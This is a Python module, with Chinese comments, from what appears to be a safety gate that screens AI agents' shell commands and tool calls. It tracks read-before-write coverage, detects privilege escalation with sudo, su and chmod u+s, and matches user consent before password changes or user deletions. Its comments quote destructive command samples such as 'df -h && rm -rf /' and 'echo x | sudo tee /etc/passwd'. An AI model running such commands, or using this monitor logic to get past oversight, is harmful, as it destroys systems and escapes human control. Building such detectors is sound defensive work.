            r"""(?:^|\s)(?:-O|-o|--output-document|--output-file)(?:=|\s+)(['\"]?)([^\s;|&'\"]+)\1"""
        )
    out: list[str] = []
    for m in opt_re.finditer(seg):
        p = m.group(2).strip()
        if not p or p in ("-", "/dev/null") or p.startswith(("http://", "https://")):
            continue
        out.append(p)
    return out


def _rbw_source_dest_targets(seg: str) -> tuple[list[str], list[str]]:
    """解析 cp/mv/install/rsync 的 (sources, destinations)。

    普通形态 `cp a b dest`：dest 是最后一个位置参数，前面全部是源；
    `-t/--target-directory DIR`：DIR 是目标，其余位置参数全是源。
    修复多源 cp / cp -t / 相对目标 dest 被误当写目标的问题。
    """
    try:
        words = shlex.split(seg)
    except ValueError:
        words = seg.split()
    if not words:
        return [], []
    positionals: list[str] = []
    target_dir: str | None = None
    i = 1
    while i < len(words):
        word = words[i]
        if word == "--":
            positionals.extend(words[i + 1:])
            break
        if word in ("-t", "--target-directory"):
            if i + 1 < len(words):
                target_dir = words[i + 1]
                i += 2
                continue
        if word.startswith("--target-directory="):
            target_dir = word.split("=", 1)[1]
            i += 1
            continue
        if word.startswith("-") and word != "-":
            # 跳过常见带值选项的下一个词，避免选项值被误当源/目标路径
            if word in ("-S", "--suffix", "-m", "--mode", "-o", "--owner", "-g", "--group"):
                i += 2
                continue
            i += 1
            continue
        positionals.append(word)
        i += 1
    if target_dir:
        return positionals, [target_dir]
    if len(positionals) > 1:
        return positionals[:-1], [positionals[-1]]
    return [], []


#: 历史读命令的覆盖度分类（read_before_write 的「已读」证据强度）：
#: - FULL：命令输出/读取了全文（cat/less/more/view/open/load，且输出没被管道截断）；
#: - PARTIAL：只看到一部分（head/tail/grep/sed -n 范围/awk，或 cat 被管道截断）。
_SHELL_FULL_READ_CMDS = ("cat", "less", "more", "view", "open", "load")
_SHELL_PARTIAL_READ_CMDS = ("head", "tail", "grep", "egrep", "fgrep", "rg", "awk")
#: 这些命令出现在管道里会截断左侧命令的输出（`cat f | head` 实际只看到前 N 行）。
_SHELL_TRUNCATING_CMDS = frozenset(_SHELL_PARTIAL_READ_CMDS)
_HEAD_TAIL_LIMIT_RE = re.compile(r"(?:-n\s*|-\s*)(\d+)")
_SED_RANGE_RE = re.compile(r"-n\s+['\"]?(\d+)\s*,\s*(\d+|\$)\s*p")
#: 读文件行数做「部分读是否实际覆盖全文」判断时的成本上限：超过这个行数一律
#: 视为部分读（不为了判定去扫一个超大文件）。
_PARTIAL_COVER_CHECK_MAX_LINES = 100_000


def _parse_head_tail_limit(seg: str) -> int | None:
    """解析 head/tail 的行数：`-n 5` / `-5` / 默认 10。tail -f 等返回 None。"""
    first_word = seg.strip().split()[0].lower() if seg.strip() else ""
    if first_word not in ("head", "tail"):
        return None
    m = _HEAD_TAIL_LIMIT_RE.search(seg)
    return int(m.group(1)) if m else 10


def _declared_read(detail: str) -> tuple[list[str], dict] | None:
    """单文件读取的路径与范围。支持裸路径、JSON 参数和首行路径加 JSON。"""
    head, sep, body = detail.partition("\n")
    args = {}
    structured = detail.startswith("{")
    if structured or sep:
        try:
            args = json.loads(detail if structured else body)
        except (ValueError, RecursionError):
            return None
        if not isinstance(args, dict):
            return None
    if structured:
        path = args.get("path") or args.get("file_path") or args.get("filePath") or args.get("filepath")
        if not isinstance(path, str):
            return None
    else:
        path = re.sub(r"^read\s+", "", head.strip(), flags=re.IGNORECASE).strip("'\"")
    if not path or path.endswith(("/", "\\")) or os.path.basename(path) in (".", ".."):
        return [], args
    return [path], args


def _history_is_append(tool: str, detail: str) -> bool:
    """网关将 append_file 映射为 write，追加片段不能证明已掌握整个文件。"""
    if "append" in tool:
        return True
    text = detail.strip()
    if not text.startswith("{"):
        head, sep, body = text.partition("\n")
        if _APPEND_MODE_RE.search(head.partition("—")[0]):
            return True
        if not sep or not body.lstrip().startswith("{"):
            return False
        text = body
    try:
        args = json.loads(text)
    except (ValueError, RecursionError):
        return False
    return isinstance(args, dict) and (
        args.get("append") is True or str(args.get("mode", "")).lower() == "append"
    )



def _history_action_failed(action: dict) -> bool:
    """仅使用明确的失败标记，避免把文件正文中的错误示例当成读取失败。"""
    return (
        action.get("is_error") is True or action.get("success") is False
        or str(action.get("status", "")).lower() in {"error", "failed", "denied", "executed_error"}
    )


def _history_read_coverage(
    hist_name: str, hist_detail_raw: str, read_keywords, profile: "OSProfile", *,
    tool: str = "", agent_type: str = "",
) -> tuple[set[str], dict[str, int | None]]:
    """历史动作的读覆盖度：返回 (全文读路径集合, 部分读路径→已读到第几行|None)。

    **不能**用整段 action_detail 的关键词子串判断：写工具的 JSON 参数/内容里出现
    "open"/"read" 等词（如路径 `/tmp/opendesk-...`）会被误判为读，其**写目标**被
    当成「已读路径」→ read_before_write 漏报（2026-11 实测）。

    覆盖度规则：
    1. 工具名含写关键词（write/edit/replace/...）→ 不是读，参数内容是数据；
    2. shell：按命令段首词分类——cat/less/more/view/open/load 全文读；head/tail/
       grep/awk 只读到一部分；`cat f | head` 这类管道截断，cat 也只算部分读；
       sed 默认输出全文算全量，`sed -n '1,10p'` 算部分，`sed -i` 是写不算读；
    3. 非 shell：read 类工具解析 args JSON 的 offset/limit（有则部分读，无则全量）；
       grep/search 类算部分读；glob/list 不算读内容。
    """
    full: set[str] = set()
    partial: dict[str, int | None] = {}

    def add_partial(paths, upto: int | None) -> None:
        for p in paths:
            if p in partial:
                old = partial[p]
                if old is None or upto is None:
                    partial[p] = None
                else:
                    partial[p] = max(old, upto)
            else:
                partial[p] = upto

    # 1) 写工具：参数内容是数据，不是读动作
    if any(kw in hist_name for kw in profile.write_keywords):
        return full, partial

    # 2) 旧版 read 也会传入 cat /path 等命令文本，沿用 shell 的分段和截断判断。
    legacy_command = False
    if hist_name == "read" and tool in ("", "read"):
        parts = hist_detail_raw.strip().split(None, 1)
        legacy_command = (
            len(parts) == 2 and parts[0].lower() in _SHELL_FULL_READ_CMDS + _SHELL_PARTIAL_READ_CMDS + ("sed",)
        )
    if legacy_command or hist_name in ("bash", "executebash", "terminal-executebash"):
        segments = _split_shell_segments(_history_command_text(hist_detail_raw))
        words = []
        for seg in segments:
            s = seg.strip()
            if s:
                words.append(s.split()[0].lower())
        has_truncating_pipe = any(w in _SHELL_TRUNCATING_CMDS for w in words)
        for seg in segments:
            s = seg.strip()
            if not s:
                continue
            first_word = s.split()[0].lower()
            paths = profile.extract_file_paths(s)
            if not paths:
                continue
            if first_word in _SHELL_FULL_READ_CMDS:
                if has_truncating_pipe:
                    # cat f | head/grep → 输出被截断，只能算部分读
                    add_partial(paths, _parse_head_tail_limit_for_pipeline(segments))
                else:
                    full.update(paths)
            elif first_word in ("head", "tail"):
                add_partial(paths, _parse_head_tail_limit(s))
            elif first_word in ("grep", "egrep", "fgrep", "rg", "awk"):
                add_partial(paths, None)
            elif first_word == "sed":
                if SED_INPLACE_RE.search(s):
                    continue  # 原地写，不是读
                m = _SED_RANGE_RE.search(s)
                if m:
                    if m.group(2) == "$" and m.group(1) == "1":
                        full.update(paths)
                    else:
                        add_partial(paths, None)
                else:
                    full.update(paths)  # sed 默认输出全文
            # find/ls/stat/wc 等不算读取文件内容
        return full, partial

    # 3) 非 shell 工具
    offset = limit = None
    first_offset = 1
    detail = hist_detail_raw.strip()
    read_paths = None
    explicit = (tool or hist_name) in {"read", "read_file", "readfile", "file_read", "filemgr-readfile"}
    if hist_name == "read" and not explicit:
        # 网关也会把搜索和列表工具归类为 read，不能据此证明全文读取。
        hist_name = tool
    declared = _declared_read(detail) if explicit and "read" in hist_name else None
    if declared is not None:
        read_paths, args = declared
        if args.get("start_line") is not None or args.get("end_line") is not None:
            # QwenPaw 的起止行均含本行。省略结束行表示一直读到末尾。
            offset = args.get("start_line")
            limit = args.get("end_line")
            if args.get("offset") is not None or args.get("limit") is not None:
                # 混合两种范围约定时，不能确认从首行读到了末尾。
                add_partial(read_paths, None)
                return full, partial
            if limit is None and offset in (1, "1"):
                full.update(read_paths)
                return full, partial
        else:
            offset, limit = args.get("offset"), args.get("limit")
            # Deep Agents 将 read_file 序列化为 read + 首行路径 + JSON。
            # 保留传统 JSON readFile 和 QwenPaw read_file 的一基约定。
            if agent_type == "deepagents" or (
                not agent_type and (tool or hist_name) == "read"
                and "\n" in detail and not detail.startswith("{")
            ):
                first_offset = 0
    elif detail.startswith("{"):
        try:
            obj = json.loads(detail)
            if isinstance(obj, dict):
                offset = obj.get("offset")
                limit = obj.get("limit")
        except Exception:  # noqa: BLE001 — 非法 JSON 按原文处理
            pass
    if "read" in hist_name:
        if read_paths is None:
            read_paths = profile.extract_file_paths(detail)
        if offset is not None or limit is not None:
            try:
                off = int(offset) if offset is not None else first_offset
                lim = int(limit) if limit is not None else None
            except (TypeError, ValueError, OverflowError):
                off = lim = None
            # 只有从首行开始的连续读取才能凭行数证明覆盖全文。
            upto = lim if off == first_offset else None
            add_partial(read_paths, upto)
        else:
            full.update(read_paths)
    elif "grep" in hist_name or "search" in hist_name:
        add_partial(profile.extract_file_paths(detail), None)
    elif "glob" in hist_name or "list" in hist_name:
        pass
    elif any(kw in hist_name for kw in read_keywords):
        # 其他含读关键词的工具（head/tail 工具名等）：保守按部分读
        add_partial(profile.extract_file_paths(detail), None)
    return full, partial


def _parse_head_tail_limit_for_pipeline(segments: list[str]) -> int | None:
    """管道截断时的行数：取管道里 head/tail 的 -n；grep/awk 截断返回 None。"""
    for seg in segments:
        s = seg.strip()
        if not s:
            continue
        fw = s.split()[0].lower()
        if fw in ("head", "tail"):
            return _parse_head_tail_limit(s)
    return None


def _file_has_at_most_lines(path: str, limit: int) -> bool:
    """文件总行数是否 <= limit（用于判断「部分读」是否实际覆盖了全文）。

    只流式读到 limit+1 行即返回；超过 _PARTIAL_COVER_CHECK_MAX_LINES 或读失败
    一律按「未覆盖」处理（保守）。
    """
    if limit <= 0 or limit > _PARTIAL_COVER_CHECK_MAX_LINES:
        return False
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for i, _ in enumerate(f, 1):
                if i > limit:
                    return False
        return True
    except Exception:  # noqa: BLE001 — 读不到就无法证明全量
        return False


def _append_only_targets(action_detail_raw: str, profile: "OSProfile") -> set[str]:
    """仅以追加方式写入的路径集合（`>>` / `tee -a`）。

    只收「该命令段没有任何覆盖写」的目标：同一段里同时出现 `>` 和 `>>` 时，
    该段整体不视为纯追加（保守，避免把覆盖目标一起豁免）。
    """
    out: set[str] = set()
    for seg in _split_shell_segments(action_detail_raw):
        seg = seg.strip()
        if not seg:
            continue
        # 剥掉 >> 后看是否还有单 >（覆盖）：有则本段不是纯追加
        seg_no_append = _APPEND_REDIRECT_RE.sub(" ", seg)
        seg_no_quotes = re.sub(r"'[^']*'|\"[^\"]*\"", "", seg_no_append)
        has_overwrite = bool(re.search(r"(?<![/\-=>])>\s*(?!&)\S", seg_no_quotes))
        if has_overwrite:
            continue
        for m in _APPEND_REDIRECT_RE.finditer(seg):
            p = m.group(1) or m.group(2) or m.group(3)
            if p:
                out.add(p)
        first_word = seg.split()[0].lower() if seg.split() else ""
        if first_word == "tee" and re.search(r"(?:^|\s)(?:-a|--append)(?:\s|$)", seg):
            out.update(profile.extract_file_paths(seg))
    return out
#: 临时目录（批量删除豁免）。与 heuristic 的 L1 判定共用 heuristic_rules.json 那一份；
#: 本模块按 startswith 用，故拼上尾随斜杠。
_TEMP_DIRS: tuple[str, ...] = tuple(
    d + "/" for d in (load_heuristic_rules().get("temp_dirs") or ())
)
#: 伪文件系统前缀：写这些路径是内核控制面动作，不存在「先读内容再覆写」的语义。
_PSEUDO_FS_PREFIXES: tuple[str, ...] = ("/sys/", "/proc/", "/dev/", "/run/")

# ==================== 引号感知命令段切分（NEW-FN-M，单一事实源）====================
_SEPARATOR_SEGMENTS = frozenset({"&&", "||", ";", "\n", "|", "&"})
#: `&` 只有在**不是重定向**时才是分隔符：`2>&1`、`>&2`、`&>file` 里的 & 是
#: 重定向语法的一部分；按分隔符拆会把 `cat /etc/crontab 2>&1` 拆成
#: `cat ... 2>` + `1`，使只读命令豁免失效（2026-12 客户误报）。
_SHELL_SEGMENT_TOKEN_RE = re.compile(r"""['";\n]|(?<![<>])&&?(?!>)|\|\|?""")


_SHELL_INTERP_HEADS = frozenset({
    "bash", "sh", "zsh", "dash", "ksh", "ash", "python", "python2", "python3",
    "perl", "ruby", "node", "nodejs", "php", "lua", "pwsh", "powershell",
})
#: 非解释器 heredoc：正文是数据（`cat <<EOF` 里的 # 行不是注释），
#: 注释剥离时必须原样保留；解释器 heredoc（`bash <<EOF`）正文是代码，正常剥。
_HEREDOC_DATA_RE = re.compile(
    r"(?ms)^([^\n]*<<-?\s*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\2[^\n]*\n)(.*?)^\3\s*$"
)


def _strip_shell_comments_simple(text: str) -> str:
    out: list[str] = []
    i = 0
    n = len(text)
    quote = ""
    escaped = False
    word_start = True
    while i < n:
        ch = text[i]
        if quote:
            out.append(ch)
            if escaped:
                escaped = False
            elif ch == "\\" and quote == '"':
                escaped = True
            elif ch == quote:
                quote = ""
            i += 1
            continue
        if ch in ("'", '"'):
            quote = ch
            out.append(ch)
            word_start = False
            i += 1
            continue
        if ch == "\\" and i + 1 < n:
            out.append(ch)
            out.append(text[i + 1])
            word_start = False
            i += 2
            continue
        if ch == "#" and word_start:
            j = text.find("\n", i)
            if j < 0:
                break
            out.append("\n")
            i = j + 1
            word_start = True
            continue
        out.append(ch)
        word_start = ch in " \t\n;|&()"
        i += 1
    return "".join(out)


def strip_shell_comments(text: str) -> str:
    """去掉 shell 注释（引号外的 ``#`` 到行尾），保留换行与其余字符。

    heredoc/脚本正文里的 ``# rm -rf /``、``# write /etc/hosts`` 是注释，不会
    执行；L1/L2 扫描前必须先剥掉，否则注释里的危险词/路径会被当真实动作
    （2026-12 专项误报）。``#`` 只有在词首（行首/空白/分隔符后）才是注释：
    ``${x#y}``、``foo#bar``、URL 锚点不受影响。

    非解释器 heredoc（``cat <<EOF``）的正文是**数据**不是注释，里面的 ``#``
    行必须原样保留（场景规则仍要能看到其中的路径）。
    """
    bodies: list[str] = []

    def _mask(match: re.Match[str]) -> str:
        cmd_line = match.group(1)
        body = match.group(4)
        words = cmd_line.strip().split()
        head = words[0].rsplit("/", 1)[-1].lower() if words else ""
        if head in _SHELL_INTERP_HEADS:
            return match.group(0)
        placeholder = f"__AM_HEREDOC_DATA_{len(bodies)}__"
        bodies.append(body)
        return f"{cmd_line}{placeholder}\n{match.group(3)}"

    masked = _HEREDOC_DATA_RE.sub(_mask, text)
    cleaned = _strip_shell_comments_simple(masked)
    for idx, body in enumerate(bodies):
        cleaned = cleaned.replace(f"__AM_HEREDOC_DATA_{idx}__", body)
    return cleaned

def _split_shell_segments(command: str) -> list[str]:
    """引号感知的命令段切分：按 &&/||/;/换行/单|/单& 切段，滤掉分隔符段。

    供 L2 各「逐段判定」复用（提权/写判定/路径提取/横向移动/删除判定）。
    旧实现用裸 re.split(r"&&|\\|\\||;|\\n")——不引号感知、缺单管道：
    - `cat f |tee g` 的 tee 写段在 read_before_write 里永远看不到（NEW-FN-M，M01/M02）；
    - `echo x | sudo tee /etc/passwd` 的 sudo 段在提权判定里不可见（同族）；
    - `echo "a; rm b"` 引号内的 ; 被切段（NEW-FP-I 已在别层感知，这里对齐）。

    heuristic.py 的 `_split_shell_commands` 委托本函数（heuristic 已 import
    logic_rules，反向导入会循环），保持单一事实源。

    ⚠️ 不要写名为 `_split_command_segments` / `_split_shell_commands` 的函数：
    heuristic.py 有同名实现（后者现委托本函数），同名冲突会静默改掉对方的分段行为
    （历史事故：`df -h && rm -rf /` 被拼成 `df -hrm -rf /`，危险模式漏检）。
    """
    segments: list[str] = []
    start = cursor = 0
    while match := _SHELL_SEGMENT_TOKEN_RE.search(command, cursor):
        token = match.group()
        cursor = match.end()
        if token in ("'", '"'):
            # 保持现有引号规则：下一处同类引号结束这一段，反斜杠不改变闭合。
            end = command.find(token, cursor)
            if end < 0:
                break
            cursor = end + 1
            continue
        segments.append(command[start:match.start()])
        start = cursor
    segments.append(command[start:])
    return [
        s for s in (seg.strip() for seg in segments)
        if s and s not in _SEPARATOR_SEGMENTS
    ]


# ==================== 提权命令段判定（NEW-FP-J）====================
# 提权关键词改为「命令位置」判定：只有段首词是提权命令才认为存在提权意图。
# 旧逻辑对整个 action_detail 做子串匹配，grep -rn "sudo" file、awk '/sudo/'、
# echo "sudo make install" 里参数/搜索模式/字面量位置的 sudo 被误判为真实提权。
# 引号感知分段：echo "a; sudo rm" 的 ; 在引号内不分段，整段首词 echo 不触发。
#: sudo 后不执行提权动作的只读/探测形态。
_SUDO_PROBE_OPTS = frozenset({
    "-l", "-ll", "--list", "-v", "--validate", "-k", "--reset-timestamp",
    "-V", "--version", "-h", "--help",
})
_SUDO_OPTS_WITH_VALUE = frozenset({
    "-u", "--user", "-g", "--group", "-p", "--prompt", "-C", "--close-from",
    "-r", "--role", "-t", "--type", "-U", "--other-user",
})
#: sudo 后可判为“只读子命令”的命令及其只读参数形态。
_SUDO_READONLY_SUBCOMMANDS = {
    "iptables": ("-l", "--list", "-s", "--list-rules", "-v", "--version"),
    "ip6tables": ("-l", "--list", "-s", "--list-rules", "-v", "--version"),
    "crontab": ("-l", "-h", "--help", "--list", "-v", "--version"),
    "passwd": ("-s", "--status", "-h", "--help"),
    "useradd": ("-h", "--help", "-d", "--defaults"),
    "userdel": ("-h", "--help"),
    "groupdel": ("-h", "--help"),
    "rm": (),
    "chmod": (),
    "chown": (),
    "dd": (),
    "mkfs": (),
    "format": (),
}


def _sudo_is_readonly_segment(args: list[str]) -> bool:
    """sudo 段是否只做探测/降权/只读子命令，不执行提权动作。"""
    i = 0
    non_root_user = False
    explicit_root = False
    while i < len(args):
        tok = args[i].lower()
        if tok in _SUDO_PROBE_OPTS:
            return True
        if tok in _SUDO_OPTS_WITH_VALUE:
            if i + 1 >= len(args):
                return False
            value = args[i + 1].lower()
            if tok in ("-u", "--user"):
                non_root_user = value not in ("root", "0", "#0")
                explicit_root = value in ("root", "0", "#0")
            if tok in ("-g", "--group"):
                non_root_user = True
            i += 2
            continue
        if tok.startswith("-"):
            i += 1
            continue
        break
    if i >= len(args):
        return False
    cmd = args[i].rsplit("/", 1)[-1].lower()
    rest = [a.lower() for a in args[i + 1:]]
    if cmd in ("true", ":", "whoami", "id"):
        # `sudo -u root ...` 显式切到 root 是提权；`sudo whoami` 只是探测。
        return not explicit_root
    readonly = _SUDO_READONLY_SUBCOMMANDS.get(cmd)
    if readonly is not None:
        if readonly == ():
            return non_root_user
        if any(a in readonly for a in rest):
            return True
    if non_root_user:
        # `sudo -u postgres psql ...` 是以服务用户运行，不是 root 提权。
        return True
    return False


def _su_targets_non_root(args: list[str]) -> bool:
    """`su - postgres -c ...` 切到非 root 用户；`su` / `su -` 仍按 root 提权。"""
    skip_next = False
    for tok in args:
        low = tok.lower()
        if skip_next:
            skip_next = False
            continue
        if low in ("-", "-l", "--login"):
            continue
        if low in ("-c", "--command", "-s", "--shell"):
            skip_next = True
            continue
        if low.startswith("-"):
            continue
        return low not in ("root", "0")
    return False


#: 管理类命令（包管理器/服务管理）：仅按「命令位置/程序名」判定（issue #15）。
_ADMIN_COMMAND_NAMES = frozenset({
    "apt", "apt-get", "aptitude", "apt-cache", "systemctl", "yum", "dnf",
    "pacman", "zypper", "apk",
})


def _sudo_target_command(args: list[str]) -> str:
    """解析 sudo 后真正的命令名（跳过选项/环境变量赋值/带值选项）。"""
    i = 0
    while i < len(args):
        tok = args[i]
        low = tok.lower()
        if re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*=.*", tok):
            i += 1
            continue
        if low in _SUDO_PROBE_OPTS:
            return ""
        if low in _SUDO_OPTS_WITH_VALUE:
            i += 2
            continue
        if tok.startswith("-"):
            i += 1
            continue
        return low.rsplit("/", 1)[-1]
    return ""


def _admin_context_in_segments(detail: str) -> bool:
    """命令文本是否在**命令位置**出现管理命令/sudo 上下文。

    - 任意段首为 sudo 且其目标程序名属于管理命令 → 合法管理上下文；
    - 段首本身是管理命令（如 `apt-get update`）也算上下文；
    - 参数/文件名里的 `apt` 子串（`cat /tmp/apt-cache.txt`）不再误判。
    """
    for seg in _split_shell_segments(detail or ""):
        seg = seg.strip()
        if not seg:
            continue
        parts = seg.split()
        if not parts:
            continue
        head = parts[0].rsplit("/", 1)[-1].lower()
        if head == "sudo":
            if _sudo_target_command(parts[1:]) in _ADMIN_COMMAND_NAMES:
                return True
            continue
        if head in _ADMIN_COMMAND_NAMES:
            return True
    return False


def _history_admin_context(action_history: list[dict[str, object]]) -> bool:
    """历史动作中是否存在真实的 sudo/管理命令上下文（命令位置判定）。"""
    for action in action_history:
        if not isinstance(action, dict):
            continue
        hist_detail = str(action.get("action_detail", "") or "")
        for seg in _split_shell_segments(hist_detail):
            seg = seg.strip()
            if not seg:
                continue
            parts = seg.split()
            if not parts:
                continue
            head = parts[0].rsplit("/", 1)[-1].lower()
            if head in ("sudo", "doas"):
                return True
            if head in _ADMIN_COMMAND_NAMES:
                return True
    return False


def _chmod_setgid_dirs_only(action_detail: str, cwd: str = "", *, strict: bool = False) -> bool:
    """chmod 仅对目录设置 setgid（如 chmod 2775 / g+s），且非递归/无 setuid。

    每次判定仅对命中的 chmod 命令尝试 stat 目标路径；路径不存在/不可访问时返回
    False，回退当前拦截行为（不因无法获取类型而放宽）。
    """
    if not action_detail:
        return False
    prefixes = {"sudo", "doas", "command", "builtin", "exec", "nohup", "time", "env", "timeout"}
    saw_chmod = False
    for seg in _split_shell_segments(action_detail):
        try:
            words = shlex.split(seg.strip())
        except ValueError:
            return False
        if not words:
            continue
        i = 0
        while i < len(words) and (
            words[i].lower() in prefixes
            or re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*=.*", words[i])
            or words[i].startswith("-")
        ):
            i += 1
        if i >= len(words):
            continue
        head = os.path.basename(words[i]).lower()
        if head != "chmod":
            if strict:
                return False
            continue
        saw_chmod = True
        args = words[i + 1:]
        if any(
            a == "--recursive" or (a.startswith("-") and not a.startswith("--") and "R" in a[1:])
            for a in args
        ):
            return False
        mode = None
        targets: list[str] = []
        end_opts = False
        for a in args:
            if not end_opts and a == "--":
                end_opts = True
                continue
            if not end_opts and a.startswith("-") and mode is None:
                continue
            if mode is None:
                mode = a
            else:
                targets.append(a)
        if not mode or not targets:
            return False
        mnum = re.fullmatch(r"([0-7])[0-7]{3}", mode)
        if mnum:
            first = int(mnum.group(1))
            if (first & 2) == 0 or (first & 4) != 0:
                return False
        elif not re.fullmatch(r"[gG]\+s", mode):
            return False
        for t in targets:
            path = os.path.expanduser(t.strip("'\""))
            if not os.path.isabs(path):
                path = os.path.join(cwd or os.getcwd(), path)
            try:
                if not os.path.isdir(path):
                    return False
            except OSError:
                return False
    return saw_chmod




def _contains_privilege_escalation(action_detail: str) -> bool:
    action_detail = strip_shell_comments(action_detail)
    # 保留原始大小写：sudo -V（版本查询）与 sudo -v（刷新凭据）语义不同。
    for seg in _split_shell_segments(action_detail):
        seg = seg.strip()
        if not seg:
            continue
        parts = seg.split()
        fw = parts[0].lower() if parts else ""
        # 段首词是多数工位命令（grep/awk/find/sed/echo/printf...）时，参数是搜索模式
        # /字面量，不是提权命令。只有 sudo/su/setuid 自身，或 chmod 设 setuid 位才算。
        if fw in ("sudo", "su"):
            # `sudo -l` / `sudo -n -l` / `sudo --list` 是**列出**当前用户的 sudo
            # 权限（只读查询），不执行任何提权命令；agent 做用户权限探测时常见。
            # `sudo -v` 刷新凭据、`sudo -k` 失效凭据、`sudo -u <非root>` 降权运行、
            # `sudo <只读子命令>`（iptables -L / crontab -l / passwd -S /
            # useradd --help）都不执行危险提权动作（2026-12 专项误报）。
            if fw == "sudo" and _sudo_is_readonly_segment(parts[1:]):
                continue
            if fw == "su" and _su_targets_non_root(parts[1:]):
                continue
            return True
        if fw == "setuid":
            return True
        if fw == "chmod" and re.search(r"\bu\s*\+\s*s\b", seg, re.IGNORECASE):
            return True
    return False

# ==================== 非交互式密码修改命令模式 ====================
def _load_l2_patterns(cat: str) -> list[str]:
    """从归一化 L2 JSON 读取某分类的 pattern 列表（单一事实源）。"""
    from ..rules_loader import load_l2
    return [p["pattern"] for p in load_l2().get(cat, [])]


def _load_l2_rule_dicts(cat: str) -> list[dict]:
    """从归一化 L2 JSON 读取完整规则条目（pattern + ask_on_match）。"""
    from ..rules_loader import load_l2
    return [
        {"pattern": p["pattern"], "ask_on_match": bool(p.get("ask_on_match", False))}
        for p in load_l2().get(cat, [])
    ]


_LOOKUP_ONLY_HEADS = frozenset({
    "man", "apropos", "whatis", "whereis", "which", "type", "help",
    "grep", "egrep", "fgrep", "rg", "ag", "ack", "ack-grep",
})


def _is_lookup_only_detail(action_detail: str) -> bool:
    """整条命令是否只是在查手册/命令位置/日志（不是真的改密码/删用户）。

    `man chpasswd`、`command -v newusers`、`grep userdel /var/log/secure`
    里的命令名是查询主题/搜索模式，不是执行（2026-12 专项误报）。
    任何一段不是查询命令就返回 False；管道到 shell 等执行链由分段后的
    非查询段自然排除。
    """
    if not action_detail:
        return False
    segments = _split_shell_segments(action_detail)
    if not segments:
        return False
    for seg in segments:
        try:
            words = shlex.split(seg.strip())
        except ValueError:
            return False
        i = 0
        while i < len(words) and (
            words[i].lower() in ("sudo", "doas", "env", "nohup", "time")
            or re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]*=.*", words[i])
        ):
            i += 1
        if i >= len(words):
            return False
        head = words[i].rsplit("/", 1)[-1].lower()
        if head == "command":
            if i + 1 >= len(words) or words[i + 1] not in ("-v", "-V"):
                return False
            continue
        if head not in _LOOKUP_ONLY_HEADS:
            return False
        rest = [a.lower() for a in words[i + 1:]]
        # man 的 -P/-H 会执行用户指定的 pager/browser；rg --pre 会执行预处理器。
        if head == "man" and any(
            a in ("-p", "--pager", "-h", "--html", "-b", "--browser")
            or a.startswith(("--pager=", "--html=", "--browser="))
            for a in rest
        ):
            return False
        if head in ("rg", "ag", "ack", "ack-grep") and any(
            a == "--pre" or a.startswith("--pre=") for a in rest
        ):
            return False
    return True


# 密码修改授权模式（归一化自 rules/l2_rules.json）
PASSWORD_MODIFY_RULES: list[dict] = _load_l2_rule_dicts("password_modify_consent")
PASSWORD_MODIFY_PATTERNS: list[str] = [r["pattern"] for r in PASSWORD_MODIFY_RULES]

# 用户/组删除命令模式（归一化自 rules/l2_rules.json）
USER_DELETION_RULES: list[dict] = _load_l2_rule_dicts("user_deletion_consent")
USER_DELETION_PATTERNS: list[str] = [r["pattern"] for r in USER_DELETION_RULES]

#: 授权提问的**相关性**判定：``ask_user_question`` 的提问正文是否与本类操作相关。
#:
#: 只在提问正文命中了密码/账户类关键词时，这条提问才有资格作为授权来源。
CONSENT_TOPIC_PATTERN = re.compile(
    r"密码|口令|passwd|password|凭据|凭证|用户|账户|账号|userdel|deluser|groupdel",
    re.IGNORECASE,
)

#: 用户回答的**否定词**。命中即视为拒绝 —— 优先于肯定词判定（「不，别删」含否定）。
CONSENT_NEGATIVE_PATTERN = re.compile(
    r"(?:"
    r"否|不|别|取消|拒绝|停止|终止|算了|算了|"
    r"\bno\b|\bnope\b|\bcancel\b|\babort\b|\bstop\b|\bdeny\b|\breject\b|"
    r"\bdecline\b|\bdon'?t\b|\bdo\s+not\b"
    r")",
    re.IGNORECASE,
)

#: 用户回答的**肯定词**。否定词优先；两者都不命中 → 意图无法判定 → 不算授权。
CONSENT_AFFIRMATIVE_PATTERN = re.compile(
    r"(?:"
    r"是|好|可以|行|嗯|对|确认|同意|继续|执行|删除|删掉|移除|修改|重置|改密|"
    r"\byes\b|\by\b|\byep\b|\byeah\b|\bok\b|\bokay\b|\bconfirm(?:ed)?\b|"
    r"\bproceed\b|\bcontinue\b|\bsure\b|\bapprove\b|\baccept\b|\bagree\b|"
    r"\bdo\s+it\b|\bgo\s+ahead\b"
    r")",
    re.IGNORECASE,
)

#: **索取型**提问：agent 向用户**索取凭据/内容**（而不是征求同意）。
#:
#: 「请输入新的登录密码」这类提问，用户的回答就是密码本身（`mypassword`），
#: 不可能出现「是/好/确认」——用户提供了内容即视为配合改密。区别于确认型提问
#: （「确认删除用户 ops 吗？」），后者必须拿到肯定回答。
CONSENT_INPUT_REQUEST_PATTERN = re.compile(
    r"(?:请|输入|提供|填写|给出|告诉我).{0,8}(?:新的?)?(?:密码|口令|passwd|password)",
    re.IGNORECASE,
)

#: 授权提问必须落在**最近 N 条动作**内。
#:
#: 防「预支授权」：一小时前问过「要重启服务吗」用户答「是」，不能拿来删今天的用户。
#: 正常流程是「问 → 答 → 立刻执行」，中间隔着大量无关动作说明这条提问与本次操作无关。
#: 取最近一条 ``ask_user_question`` 判定，更早的一律不认（不做「往前翻找任意一条」）。
CONSENT_MAX_DISTANCE = 5

#: 授权时效（秒）。仅当提问与本次动作**都**带 ``called_at`` 时生效；缺任一侧则跳过
#: 时间窗，由 ``CONSENT_MAX_DISTANCE`` 兜底。可用环境变量覆盖。
CONSENT_TTL_SECONDS = 300

#: 「shell 工具」的动作类型集合。
#:
#: 与 L2 其他规则（read_before_write / 写意图判定）保持同一口径：OpenDesk 注册的
#: ``executeBash``（以及旧版 ``terminal-executeBash``）同样是 shell 工具。授权类规则
#: 只认裸 ``bash`` 时，经 AgentGate 透传的工具名会让整条规则**命中不了** ——
#: 不是「判未授权」，而是「规则根本没跑」（OpenDesk 链路实测缺陷）。
BASH_LIKE_ACTION_TYPES = ("bash", "executebash", "terminal-executebash")

#: 「向用户提问」的动作类型：标准名 + OpenDesk 注册名。
#:
#: OpenDesk 的 AskUserTool 注册名是 ``askUser``（消息里也可能带 ``interaction-`` 前缀）。
